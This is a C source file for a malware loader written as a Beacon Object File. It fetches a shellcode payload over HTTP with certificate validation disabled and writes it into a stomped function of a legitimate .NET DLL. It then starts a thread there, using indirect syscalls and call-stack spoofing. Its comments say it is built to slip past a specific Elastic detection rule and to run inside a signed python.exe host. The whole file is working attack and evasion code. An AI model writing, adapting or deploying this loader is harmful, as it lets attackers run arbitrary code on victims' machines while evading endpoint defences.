/*
 * quiet-ledger loader BOF
 *
 * Fetches a raw x64 shellcode payload over HTTP(S) with WinINet, writes it
 * into an exported function of a file-backed non-System32 DLL
 * (mscordacwks.dll!CLRDataCreateInstance), restores page protection and starts
 * a thread at the stomped function.
 *
 * Called by stage1/agent.py (inside the signed python.exe host) through
 * loader/bof_loader.py.
 *
 * BOF entry: void go(char* args, int len, char* out, int outcap)
 *   args: z:<payload_url>
 */
typedef unsigned char u8;
typedef unsigned short u16;
typedef unsigned int u32;
typedef unsigned long long u64;
typedef void* ptr;
typedef long i32;

__declspec(dllimport) ptr KERNEL32$LoadLibraryExA(const char* name, ptr file, u32 flags);
__declspec(dllimport) ptr KERNEL32$GetProcAddress(ptr mod, const char* name);
__declspec(dllimport) ptr KERNEL32$VirtualAlloc(ptr addr, u64 size, u32 type, u32 prot);
__declspec(dllimport) ptr KERNEL32$CreateThread(ptr sec, u64 stack, ptr start, ptr param, u32 flags, u32* tid);
__declspec(dllimport) u32 KERNEL32$GetLastError(void);
__declspec(dllimport) ptr KERNEL32$GetModuleHandleA(const char* name);

__declspec(dllimport) ptr WININET$InternetOpenA(const char* agent, u32 access, const char* proxy,
                                                const char* bypass, u32 flags);
__declspec(dllimport) ptr WININET$InternetOpenUrlA(ptr h, const char* url, const char* headers,
                                                   u32 hdrlen, u32 flags, u64 ctx);
__declspec(dllimport) int WININET$InternetReadFile(ptr h, ptr buf, u32 toread, u32* read);
__declspec(dllimport) int WININET$InternetSetOptionA(ptr h, u32 option, ptr buf, u32 len);
__declspec(dllimport) int WININET$InternetCloseHandle(ptr h);

__declspec(dllimport) i32 NTDLL$NtProtectVirtualMemory(ptr proc, ptr* base, u64* size, u32 newprot, u32* oldprot);

#include "patch_blob.h"

#pragma function(memset)
void* __cdecl memset(void* dst, int c, unsigned long long n) {
    volatile unsigned char* p = (volatile unsigned char*)dst;
    while (n--) *p++ = (unsigned char)c;
    return dst;
}

#define MEM_COMMIT   0x1000
#define MEM_RESERVE  0x2000
#define PAGE_READWRITE 0x04

#define INTERNET_FLAG_RELOAD              0x80000000u
#define INTERNET_FLAG_NO_CACHE_WRITE      0x04000000u
#define INTERNET_FLAG_IGNORE_CERT_CN_INVALID   0x00001000u
#define INTERNET_FLAG_IGNORE_CERT_DATE_INVALID 0x00002000u
#define INTERNET_FLAG_IGNORE_REDIRECT_TO_HTTP  0x00008000u
#define INTERNET_FLAG_IGNORE_REDIRECT_TO_HTTPS 0x00004000u

#define INTERNET_OPTION_SECURITY_FLAGS 31
#define SECURITY_FLAG_IGNORE_UNKNOWN_CA       0x00000100u
#define SECURITY_FLAG_IGNORE_WRONG_USAGE      0x00000200u
#define SECURITY_FLAG_IGNORE_CERT_CN_INVALID  0x00001000u
#define SECURITY_FLAG_IGNORE_CERT_DATE_INVALID 0x00002000u

#define MAX_PAYLOAD (4u * 1024u * 1024u)

static const char g_dll[]  = "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\mscordacwks.dll";
static const char g_func[] = "CLRDataCreateInstance";

static void copy_bytes(void* dst, const void* src, u32 n) {
    u8* d = (u8*)dst;
    const u8* s = (const u8*)src;
    while (n--) *d++ = *s++;
}

static char g_out[4096];
static u32 g_out_len = 0;
static void out_reset(void) { g_out_len = 0; g_out[0] = 0; }
static void out_ch(char c) {
    if (g_out_len + 1 < sizeof(g_out)) { g_out[g_out_len++] = c; g_out[g_out_len] = 0; }
}
static void out_str(const char* s) { while (*s) out_ch(*s++); }
static void out_hex(u64 v) {
    static const char* h = "0123456789ABCDEF";
    out_str("0x");
    for (int i = 60; i >= 0; i -= 4) out_ch(h[(v >> i) & 0xF]);
}
static void out_dec(u32 v) {
    char tmp[12]; int n = 0;
    if (v == 0) { out_ch('0'); return; }
    while (v) { tmp[n++] = (char)('0' + (v % 10)); v /= 10; }
    while (n--) out_ch(tmp[n]);
}

static int str_eq(const char* a, const char* b) {
    while (*a && *b) { if (*a != *b) return 0; a++; b++; }
    return *a == *b;
}

static const char* parse_url_arg(const char* buf, u32 len) {
    if (len < 3 || buf[0] != 'z') return 0;
    return buf + 1; /* NUL-terminated by loader */
}

/* ---- stack spoofing + indirect syscall helpers ---- */
typedef ptr (__cdecl *PFN_PATCH)(ptr fn, int nargs, ptr gadget, ...);

static u64 g_gadget = 0;      /* ntdll call r12 */
static u64 g_syscall = 0;     /* ntdll syscall; ret */
static PFN_PATCH g_patch = 0;
static ptr g_stub_ntprotect = 0;

static int find_ntdll_gadgets(void) {
    u8* base = (u8*)KERNEL32$GetModuleHandleA("ntdll.dll");
    u32 lfanew, i;
    u16 nsec, optsz;
    u8* nt;
    u8* sec;
    if (!base) return -1;
    lfanew = *(u32*)(base + 0x3C);
    nt = base + lfanew;
    nsec = *(u16*)(nt + 6);
    optsz = *(u16*)(nt + 20);
    sec = nt + 24 + optsz;
    for (i = 0; i < nsec; i++, sec += 40) {
        u32 vsize = *(u32*)(sec + 8);
        u32 va = *(u32*)(sec + 12);
        u32 chars = *(u32*)(sec + 36);
        u8* data;
        u32 j;
        if (!(chars & 0x20000000u)) continue;
        data = base + va;
        for (j = 0; j + 3 <= vsize; j++) {
            if (!g_gadget && data[j] == 0x41 && data[j + 1] == 0xFF && data[j + 2] == 0xD4)
                g_gadget = (u64)(data + j);
            if (!g_syscall && data[j] == 0x0F && data[j + 1] == 0x05 && data[j + 2] == 0xC3)
                g_syscall = (u64)(data + j);
            if (g_gadget && g_syscall) return 0;
        }
    }
    return (g_gadget && g_syscall) ? 0 : -1;
}

static int init_spoof(void) {
    if (find_ntdll_gadgets() != 0) return -1;
    /* Patch/Fixup + stub live in the BOF image (already executable via the BOF loader).
     * No RWX VirtualAlloc here: Elastic's "Shellcode Execution via Python Script"
     * rule matches VirtualAlloc with unbacked_rwx/allocate_shellcode from python.exe. */
    g_patch = (PFN_PATCH)(const void*)g_patch_blob;
    g_stub_ntprotect = (ptr)((const u8*)g_patch_blob + PATCH_STUB_OFF);
    return 0;
}

static long spoof_ntprotect(ptr proc, ptr* base, u64* size, u32 newprot, u32* oldprot) {
    /* Patch(stub, 6, gadget, arg1..arg6) -> indirect syscall via ntdll syscall;ret */
    ptr ret = g_patch(g_stub_ntprotect, 6, (ptr)g_gadget,
                      proc, base, size, (ptr)(u64)newprot, oldprot, (ptr)g_syscall);
    return (long)(i32)(u64)ret;
}

static ptr spoof_create_thread(ptr start, u32* tid) {
    /* CreateThread(lpAttr=0, stack=0, start, param=0, flags=0, lpThreadId) */
    ptr fn = KERNEL32$GetProcAddress(KERNEL32$GetModuleHandleA("kernel32.dll"), "CreateThread");
    if (!fn) return 0;
    return g_patch(fn, 6, (ptr)g_gadget,
                   (ptr)0, (ptr)0, start, (ptr)0, (ptr)0, tid);
}

void go(char* args, int len, char* out, int outcap) {
    const char* url;
    ptr hNet, hUrl;
    unsigned char* payload;
    u32 total = 0;

    out_reset();
    url = parse_url_arg(args, (u32)len);
    if (!url || !*url) {
        out_str("usage: z:<payload_url>\n");
        goto done;
    }

    payload = (unsigned char*)KERNEL32$VirtualAlloc(0, MAX_PAYLOAD, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!payload) {
        out_str("VirtualAlloc failed\n");
        goto done;
    }

    hNet = WININET$InternetOpenA("Mozilla/5.0", 0 /* PRECONFIG */, 0, 0, 0);
    if (!hNet) {
        out_str("InternetOpen failed\n");
        goto done;
    }
    hUrl = WININET$InternetOpenUrlA(hNet, url, 0, 0,
                                    INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE |
                                    INTERNET_FLAG_IGNORE_CERT_CN_INVALID |
                                    INTERNET_FLAG_IGNORE_CERT_DATE_INVALID |
                                    INTERNET_FLAG_IGNORE_REDIRECT_TO_HTTP |
                                    INTERNET_FLAG_IGNORE_REDIRECT_TO_HTTPS,
                                    0);
    if (!hUrl) {
        out_str("InternetOpenUrl failed: "); out_dec(KERNEL32$GetLastError()); out_str("\n");
        WININET$InternetCloseHandle(hNet);
        goto done;
    }
    {
        u32 secFlags = SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_WRONG_USAGE |
                       SECURITY_FLAG_IGNORE_CERT_CN_INVALID | SECURITY_FLAG_IGNORE_CERT_DATE_INVALID;
        WININET$InternetSetOptionA(hUrl, INTERNET_OPTION_SECURITY_FLAGS, &secFlags, sizeof(secFlags));
    }

    for (;;) {
        u32 got = 0;
        u32 space = MAX_PAYLOAD - total;
        if (space == 0) break;
        u32 want = space > 0x10000u ? 0x10000u : space;
        if (!WININET$InternetReadFile(hUrl, payload + total, want, &got)) {
            out_str("InternetReadFile failed: "); out_dec(KERNEL32$GetLastError()); out_str("\n");
            break;
        }
        if (got == 0) break;
        total += got;
    }
    WININET$InternetCloseHandle(hUrl);
    WININET$InternetCloseHandle(hNet);

    if (total == 0) {
        out_str("empty payload\n");
        goto done;
    }
    out_str("downloaded "); out_dec(total); out_str(" bytes\n");

    {
        ptr mod = KERNEL32$LoadLibraryExA(g_dll, 0, 0x1 /* DONT_RESOLVE_DLL_REFERENCES */);
        ptr target;
        u64 size;
        ptr base;
        u32 oldProt = 0, dummy = 0, tid = 0;
        i32 st;
        ptr hThread;

        if (!mod) {
            out_str("LoadLibraryEx failed: "); out_dec(KERNEL32$GetLastError()); out_str("\n");
            goto done;
        }
        target = KERNEL32$GetProcAddress(mod, g_func);
        if (!target) {
            out_str("GetProcAddress failed: "); out_dec(KERNEL32$GetLastError()); out_str("\n");
            goto done;
        }
        out_str("target "); out_hex((u64)target); out_str("\n");

        if (init_spoof() != 0) {
            out_str("spoof init failed\n");
            goto done;
        }
        out_str("gadget "); out_hex(g_gadget); out_str(" syscall "); out_hex(g_syscall); out_str("\n");

        base = target;
        size = total;
        st = spoof_ntprotect((ptr)(long long)-1, &base, &size, PAGE_READWRITE, &oldProt);
        if (st < 0) {
            out_str("NtProtectVirtualMemory(RW) failed: "); out_hex((u64)(u32)st); out_str("\n");
            goto done;
        }
        copy_bytes(target, payload, total);
        base = target;
        size = total;
        st = spoof_ntprotect((ptr)(long long)-1, &base, &size, oldProt, &dummy);
        if (st < 0) {
            out_str("NtProtectVirtualMemory(restore) failed: "); out_hex((u64)(u32)st); out_str("\n");
            goto done;
        }
        out_str("stomped, starting thread\n");

        hThread = spoof_create_thread(target, &tid);
        if (!hThread) {
            out_str("CreateThread failed: "); out_dec(KERNEL32$GetLastError()); out_str("\n");
            goto done;
        }
        out_str("thread started tid="); out_dec(tid); out_str("\n");
    }

done:
    if (out && outcap > 0) {
        u32 m = g_out_len;
        if (m > (u32)(outcap - 1)) m = (u32)(outcap - 1);
        copy_bytes(out, g_out, m);
        out[m] = 0;
    }
}
